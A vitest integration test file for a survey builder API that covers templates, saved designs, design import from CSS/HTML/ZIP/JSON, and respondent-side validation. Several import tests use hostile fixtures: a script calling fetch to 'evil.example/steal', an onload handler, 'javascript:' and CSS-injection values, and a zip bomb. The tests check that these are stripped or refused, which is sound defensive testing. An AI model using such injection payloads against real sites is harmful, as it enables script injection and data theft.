/**
 * Survey builder v2 (2026-12 revamp): templates bring their design, saved templates keep theirs,
 * saved designs (question bank kind THEME), design import from CSS/HTML/ZIP/JSON without running
 * anything, large drafts (logo and background picture) and the new question settings at the respondent.
 */
import { vi } from 'vitest';

vi.hoisted(() => {
  process.env.ALLOW_SIGNUP = 'true';
  process.env.CALLBACK_WORKER = 'off';
  process.env.JOB_WORKER = 'off';
  process.env.PLATFORM_AUTOMATION = 'off';
  process.env.SIGNUP_RATE_PER_MINUTE = '100';
});

import JSZip from 'jszip';
import request from 'supertest';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { SURVEY_TEMPLATES, TEMPLATE_CATEGORIES, THEME_PRESETS } from '@zapx/survey-schema';
import { createApp, type ApiApp } from '../src/http/app';
import { fontFor, themeFromCss, toHex } from '../src/library/design-import';
import { ensureLaunchCountry } from './support/launch-country';

const run = `bv${Date.now().toString(36)}`;
let app: ApiApp;
let http: ReturnType<typeof request>;
let auth: Record<string, string>;
let projectId: string;

// 1x1 PNG
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=', 'base64');

beforeAll(async () => {
  app = createApp();
  await app.init();
  http = request(app.getHttpServer());
  const reg = await http
    .post('/api/auth/register')
    .send({ organization: `Org ${run}`, name: 'Admin', email: `a-${run}@test.zapx`, password: 'correct-horse-battery' })
    .expect(201);
  auth = { Authorization: `Bearer ${reg.body.token}` };
  projectId = (
    await http
      .post('/api/projects')
      .set(auth)
      .send({ name: `P ${run}` })
      .expect(201)
  ).body.id;
});

afterAll(async () => {
  await app?.close();
});

const importDesign = (fileName: string, data: Buffer, base?: unknown) =>
  http
    .post('/api/library/designs/import')
    .set(auth)
    .send({ fileName, data: data.toString('base64'), base });

describe('template library', () => {
  it('has a template with a design for every category', async () => {
    const list = (await http.get('/api/library/templates').set(auth).expect(200)).body as Array<{ category: string; design: string }>;
    expect(list.length).toBeGreaterThanOrEqual(20);
    for (const c of TEMPLATE_CATEGORIES) expect(list.some((t) => t.category === c)).toBe(true);
    for (const t of list) expect(THEME_PRESETS[t.design]).toBeTruthy();
  });

  it('a survey made from a template starts with the template design', async () => {
    const t = SURVEY_TEMPLATES.find((x) => x.key === 'patient-experience')!;
    const s = await http.post(`/api/projects/${projectId}/surveys`).set(auth).send({ name: 'Patients', template: t.key }).expect(201);
    const detail = (await http.get(`/api/surveys/${s.body.id}/draft`).set(auth).expect(200)).body;
    const theme = (detail.version ?? detail).presentation.theme;
    expect(theme.preset).toBe('clinical');
    expect(theme.accent).toBe(THEME_PRESETS.clinical!.theme.accent);
  });

  it('save as template keeps the design; a survey from it gets that design', async () => {
    const design = { ...THEME_PRESETS.midnight!.theme, preset: 'midnight', headerText: 'Acme panel' };
    const item = await http
      .post('/api/library')
      .set(auth)
      .send({ kind: 'SURVEY', name: 'My template', category: 'Retail', content: SURVEY_TEMPLATES[0]!.definition, design })
      .expect(201);
    const s = await http
      .post(`/api/projects/${projectId}/surveys`)
      .set(auth)
      .send({ name: 'From mine', libraryItemId: item.body.id })
      .expect(201);
    const detail = (await http.get(`/api/surveys/${s.body.id}/draft`).set(auth).expect(200)).body;
    const theme = (detail.version ?? detail).presentation.theme;
    expect(theme.preset).toBe('midnight');
    expect(theme.headerText).toBe('Acme panel');
    // An invalid design is refused.
    await http
      .post('/api/library')
      .set(auth)
      .send({ kind: 'SURVEY', name: 'Bad', content: SURVEY_TEMPLATES[0]!.definition, design: { accent: 'red;}' } })
      .expect(400);
  });
});

describe('saved designs and large drafts', () => {
  it('stores and lists designs (kind THEME), validated', async () => {
    await http
      .post('/api/library')
      .set(auth)
      .send({ kind: 'THEME', name: 'Acme', category: 'Design', content: { accent: '#ff0000' } })
      .expect(201);
    await http
      .post('/api/library')
      .set(auth)
      .send({ kind: 'THEME', name: 'Bad', content: { accent: 'url(x)' } })
      .expect(400);
    const list = (await http.get('/api/library?kind=THEME').set(auth).expect(200)).body as Array<{
      name: string;
      content: { accent: string };
    }>;
    expect(list.find((d) => d.name === 'Acme')?.content.accent).toBe('#ff0000');
  });

  it('saves a draft design with a background picture over 100 kB', async () => {
    const s = await http.post(`/api/projects/${projectId}/surveys`).set(auth).send({ name: 'Big design' }).expect(201);
    const draft = (await http.get(`/api/surveys/${s.body.id}/draft`).set(auth).expect(200)).body;
    const version = draft.version ?? draft;
    const picture = `data:image/jpeg;base64,${Buffer.alloc(300_000, 7).toString('base64')}`;
    const presentation = {
      ...version.presentation,
      theme: { ...version.presentation.theme, backgroundStyle: 'image', backgroundImage: picture },
    };
    await http
      .put(`/api/surveys/${s.body.id}/draft/presentation`)
      .set(auth)
      .send({ presentation, expectedUpdatedAt: version.updatedAt })
      .expect(200);
  });
});

describe('design import', () => {
  it('reads colours, fonts and radius from CSS', () => {
    expect(toHex('#abc')).toBe('#aabbcc');
    expect(toHex('rgb(255, 0, 16)')).toBe('#ff0010');
    // Named fonts SampCode offers are kept as they are (ADR 0068); others map to the closest style family.
    expect(fontFor('"Playfair Display", serif')).toBe('playfair');
    expect(fontFor('Georgia, serif')).toBe('georgia');
    expect(fontFor('Inter, sans-serif')).toBe('inter');
    expect(fontFor('"Cormorant", serif')).toBe('elegant');
    expect(fontFor('"PT Serif", serif')).toBe('serif');
    const found: string[] = [];
    const t = themeFromCss(
      ':root{--primary:#e11d48;--radius:0.5rem}body{background:#fafafa;color:#111;font-family:Poppins,sans-serif}.card{background:#fff}',
      found,
    );
    expect(t).toMatchObject({
      accent: '#e11d48',
      background: '#fafafa',
      text: '#111111',
      surface: '#ffffff',
      font: 'poppins',
      radius: 8,
    });
    expect(found.length).toBeGreaterThan(3);
  });

  it('imports an HTML page without running its scripts, and says what it ignored', async () => {
    const html = `<html><head><style>body{background:linear-gradient(90deg,#0f172a,#1e3a8a);color:#f8fafc}button{background:#22d3ee;border-radius:999px}</style>
      <script>fetch('https://evil.example/steal')</script><link rel="stylesheet" href="https://cdn.example/x.css"></head>
      <body onload="alert(1)"><img src="https://evil.example/logo.png"></body></html>`;
    const r = await importDesign('landing.html', Buffer.from(html)).expect(200);
    expect(r.body.theme).toMatchObject({
      backgroundStyle: 'gradient',
      background: '#0f172a',
      background2: '#1e3a8a',
      accent: '#22d3ee',
      preset: 'custom',
    });
    expect(r.body.ignored.join(' ')).toMatch(/Scripts/);
    expect(r.body.ignored.join(' ')).toMatch(/Event handlers/);
    expect(r.body.ignored.join(' ')).toMatch(/External style sheets/);
    expect(JSON.stringify(r.body.theme)).not.toMatch(/evil|script|alert/);
  });

  it('imports a ZIP with CSS, a logo and a background, skipping scripts', async () => {
    const zip = new JSZip();
    zip.file('site/styles.css', ':root{--brand:#16a34a}body{background-color:#f0fdf4;color:#052e16}');
    zip.file('site/app.js', 'alert(1)');
    zip.file('site/img/logo.png', PNG);
    zip.file('site/img/background.png', PNG);
    const data = await zip.generateAsync({ type: 'nodebuffer' });
    const r = await importDesign('brand.zip', data).expect(200);
    expect(r.body.theme.accent).toBe('#16a34a');
    expect(r.body.theme.logo).toMatch(/^data:image\/png;base64,/);
    expect(r.body.theme.backgroundImage).toMatch(/^data:image\/png;base64,/);
    expect(r.body.theme.backgroundStyle).toBe('image');
    expect(r.body.ignored.join(' ')).toMatch(/Script and program files/);
  });

  it('imports a SampCode design or survey file, keeps the base for anything missing, refuses junk', async () => {
    const file = {
      format: 'sampcode-survey',
      version: 1,
      definition: {},
      presentation: { theme: { ...THEME_PRESETS.ocean!.theme, preset: 'ocean' } },
    };
    const r = await importDesign('survey.sampcode.json', Buffer.from(JSON.stringify(file))).expect(200);
    expect(r.body.theme.accent).toBe(THEME_PRESETS.ocean!.theme.accent);
    const css = await importDesign('only-accent.css', Buffer.from('button{background:#123456}'), { headerText: 'Kept' }).expect(200);
    expect(css.body.theme.headerText).toBe('Kept');
    await importDesign('notes.txt', Buffer.from('hello')).expect(400);
    await importDesign('empty.css', Buffer.from('p{margin:0}')).expect(400);
    await importDesign('broken.zip', Buffer.from('not a zip')).expect(400);
    await importDesign('x.json', Buffer.from('{"accent":"javascript:alert(1)"}')).expect(400);
  });

  it('refuses ZIP files that unpack too large', async () => {
    const zip = new JSZip();
    zip.file('huge.css', 'a'.repeat(13_000_000));
    const data = await zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
    expect(data.length).toBeLessThan(3_000_000);
    const r = await importDesign('bomb.zip', data).expect(400);
    expect(r.body.message).toMatch(/more than 12 MB/);
  });
});

describe('new question settings at the respondent', () => {
  it('checks minimum length, format pattern and custom required message', async () => {
    const definition = {
      schemaVersion: 1,
      title: 'Checks',
      pages: [
        {
          id: 'P1',
          questions: [
            { id: 'MEMBER', type: 'open', text: 'Member number', pattern: '^[A-Z]{2}[0-9]{6}$', patternMessage: 'Use AB123456.' },
            { id: 'WHY', type: 'open', text: 'Why?', minLength: 10 },
            {
              id: 'PICK',
              type: 'single',
              text: 'Pick',
              display: 'search',
              options: [{ code: 1, label: 'A' }],
              requiredMessage: 'Pick one please.',
            },
          ],
        },
      ],
    };
    const s = await http.post(`/api/projects/${projectId}/surveys`).set(auth).send({ name: 'Checks', definition }).expect(201);
    await ensureLaunchCountry(http, s.body.id, auth);
    await http.post(`/api/surveys/${s.body.id}/publish`).set(auth).expect(201);
    const links = (await http.get(`/api/surveys/${s.body.id}/links`).set(auth).expect(200)).body;
    const u = new URL(links.publicUrl);
    const start = (
      await http
        .post(`/api/public/s/${u.pathname.split('/').pop()}/start`)
        .send({ query: {} })
        .expect(200)
    ).body;
    const bad = await http.post(`/api/public/r/${start.token}/answers`).send({ pageId: 'P1', answers: { MEMBER: 'x1', WHY: 'short' } });
    const text = JSON.stringify(bad.body);
    expect(text).toContain('Use AB123456.');
    expect(text).toContain('10');
    expect(text).toContain('Pick one please.');
  });
});
